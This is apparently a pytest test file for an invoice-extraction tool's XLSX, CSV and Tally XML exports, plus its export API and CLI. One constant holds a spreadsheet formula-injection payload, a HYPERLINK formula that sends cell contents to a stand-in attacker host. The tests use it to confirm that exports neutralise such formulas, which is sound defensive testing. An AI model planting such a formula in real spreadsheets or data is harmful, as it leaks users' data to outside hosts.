import csv
import io
import xml.etree.ElementTree as ET
import zipfile
from datetime import date

import pytest
from conftest import INVOICE_LINES, make_pdf
from fakes import INVOICE, fake_llm
from fastapi.testclient import TestClient
from openpyxl import load_workbook

from invoicelens import export, service
from invoicelens.cli import main
from invoicelens.models import ExtractionResult, Invoice
from invoicelens.server import create_app
from invoicelens.store import Store

EVIL = '=HYPERLINK("http://evil.example/?d="&A1,"Click")'


def add(store, tmp_path, name, **fields):
    path = tmp_path / f"{name}.pdf"
    path.write_bytes(make_pdf([*INVOICE_LINES, (72, 100, name)]))
    return service.process(path, store, fake_llm(invoice={**INVOICE, **fields})).document_id


@pytest.fixture
def store(tmp_path):
    store = Store(tmp_path / "data")
    add(store, tmp_path, "good")  # adds up and is found on the page: no review needed
    add(store, tmp_path, "wrong", invoice_number="INV-9", total=2000.0)  # doesn't add up: pending
    add(store, tmp_path, "evil", invoice_number="INV-7", seller_name=EVIL)  # not on the page: pending
    rejected = add(store, tmp_path, "rejected", invoice_number="INV-5", invoice_date="2026-02-01")
    store.set_review(rejected, "rejected")
    return store


def test_xlsx_has_both_sheets_typed_values_and_no_rejected(store):
    out = export.export(store, "xlsx")
    wb = load_workbook(io.BytesIO(out.data))
    assert wb.sheetnames == ["Invoices", "Line items"]
    rows = list(wb["Invoices"].iter_rows(values_only=True))
    header, body = rows[0], rows[1:]
    assert header[:5] == ("Document ID", "File", "Review status", "Invoice number", "Invoice date")
    assert len(body) == 3 and out.count == 3  # the rejected invoice is left out
    good = next(r for r in body if r[2] == "not_needed")
    assert good[4].date() == date(2026, 3, 1) and good[header.index("Total")] == 1575.0
    assert {r[2] for r in body} == {"not_needed", "pending"}
    assert len(list(wb["Line items"].iter_rows(values_only=True))) == 4


def test_xlsx_never_writes_document_text_as_a_formula(store):
    out = export.export(store, "xlsx")
    sheet = zipfile.ZipFile(io.BytesIO(out.data)).read("xl/worksheets/sheet1.xml").decode()
    assert "<f>" not in sheet  # no formulas at all
    wb = load_workbook(io.BytesIO(out.data))
    cell = next(c for row in wb["Invoices"].iter_rows() for c in row if c.value == EVIL)
    assert cell.data_type == "s"


def test_csv_neutralises_formulas_and_opens_in_excel_as_utf8(store):
    out = export.export(store, "csv")
    assert out.data.startswith(b"\xef\xbb\xbf")
    rows = list(csv.DictReader(io.StringIO(out.data.decode("utf-8-sig"))))
    assert "'" + EVIL in {r["Seller"] for r in rows}
    assert export.safe_text("-2+3") == "'-2+3" and export.safe_text("Acme") == "Acme"


def amounts(voucher):
    return [float(e.find("AMOUNT").text) for e in voucher.findall("ALLLEDGERENTRIES.LIST")]


def test_tally_takes_only_checked_invoices_that_balance(store):
    out = export.export(store, "tally")
    root = ET.fromstring(out.data)
    vouchers = root.findall(".//VOUCHER")
    assert root.find(".//REPORTNAME").text == "Vouchers" and len(vouchers) == out.count == 1
    v = vouchers[0]
    assert v.get("VCHTYPE") == "Purchase" and v.find("DATE").text == "20260301"
    assert v.find("REFERENCE").text == "INV-2041" and v.find("PARTYLEDGERNAME").text == "Acme Traders"
    entries = {e.find("LEDGERNAME").text: (e.find("ISDEEMEDPOSITIVE").text, float(e.find("AMOUNT").text))
               for e in v.findall("ALLLEDGERENTRIES.LIST")}
    assert entries == {"Acme Traders": ("No", 1575.0), "Purchase": ("Yes", -1500.0),
                       "Input CGST": ("Yes", -37.5), "Input SGST": ("Yes", -37.5)}
    assert sum(amounts(v)) == 0
    bill = v.find("ALLLEDGERENTRIES.LIST/BILLALLOCATIONS.LIST")
    assert bill.find("NAME").text == "INV-2041" and bill.find("BILLTYPE").text == "New Ref"


def test_tally_with_pending_skips_what_does_not_add_up_and_escapes_names(store):
    out = export.export(store, "tally", include_pending=True)
    assert out.count == 2
    assert len(out.skipped) == 1 and "INV-9" in out.skipped[0] and "doesn't add up" in out.skipped[0]
    names = [v.find("PARTYLEDGERNAME").text for v in ET.fromstring(out.data).findall(".//VOUCHER")]
    assert EVIL in names  # escaped in the file, and read back exactly
    assert b'&quot;&amp;A1' in out.data or b'"&amp;A1' in out.data


def test_round_off_and_igst_and_custom_ledgers():
    inv = Invoice(invoice_number="X1", invoice_date="2026-05-01", seller_name="Lotus", subtotal=1000.0,
                  igst=180.40, total=1180.0)
    ledgers = export.TallyLedgers.from_pairs(["purchase=Purchase @ 18%", "round_off=Rounding"])
    entries = export.voucher_entries(ExtractionResult(invoice=inv), ledgers)
    assert entries == [("Lotus", 1180.0), ("Purchase @ 18%", -1000.0), ("Input IGST", -180.4), ("Rounding", 0.4)]
    assert round(sum(a for _, a in entries), 2) == 0
    with pytest.raises(ValueError):
        export.TallyLedgers.from_pairs(["nonsense=X"])


def test_tally_problems():
    def problem(**fields):
        base = {"invoice_number": "X", "invoice_date": "2026-05-01", "seller_name": "S", "subtotal": 100.0,
                "igst": 18.0, "total": 118.0}
        return export.tally_problem(ExtractionResult(invoice=Invoice(**{**base, **fields})))

    assert problem() is None
    assert "missing invoice_number" in problem(invoice_number=None)
    assert "not YYYY-MM-DD" in problem(invoice_date="01/05/2026")
    assert "USD" in problem(currency="USD")
    assert "doesn't add up" in problem(total=218.0)


def test_tally_ledgers_lists_each_supplier_once(store):
    out = export.export(store, "tally-ledgers")
    ledgers = ET.fromstring(out.data).findall(".//LEDGER")
    assert ET.fromstring(out.data).find(".//REPORTNAME").text == "All Masters"
    assert [(x.get("NAME"), x.find("PARENT").text) for x in ledgers] == [("Acme Traders", "Sundry Creditors")]


def test_date_range(store):
    assert export.export(store, "xlsx", date_from="2026-03-02").count == 0
    assert export.export(store, "xlsx", date_to="2026-03-01").count == 3


def test_api_download(store, monkeypatch):
    client = TestClient(create_app(store=store, llm_factory=fake_llm))
    r = client.get("/api/export?format=xlsx")
    assert r.status_code == 200 and r.headers["content-disposition"] == 'attachment; filename="invoices.xlsx"'
    assert r.headers["x-exported-count"] == "3"
    assert client.get("/api/export?format=pdf").status_code == 422
    monkeypatch.setenv("INVOICELENS_API_KEY", "k")
    assert client.get("/api/export").status_code == 401


def test_cli_export(store, tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("INVOICELENS_DATA_DIR", str(store.dir))
    out = tmp_path / "p.xml"
    assert main(["export", "--format", "tally", "--include-pending", "--out", str(out)]) == 0
    assert out.exists() and len(ET.parse(out).getroot().findall(".//VOUCHER")) == 2
    err = capsys.readouterr().err
    assert "wrote 2 invoices" in err and "skipped" in err and "test company" in err
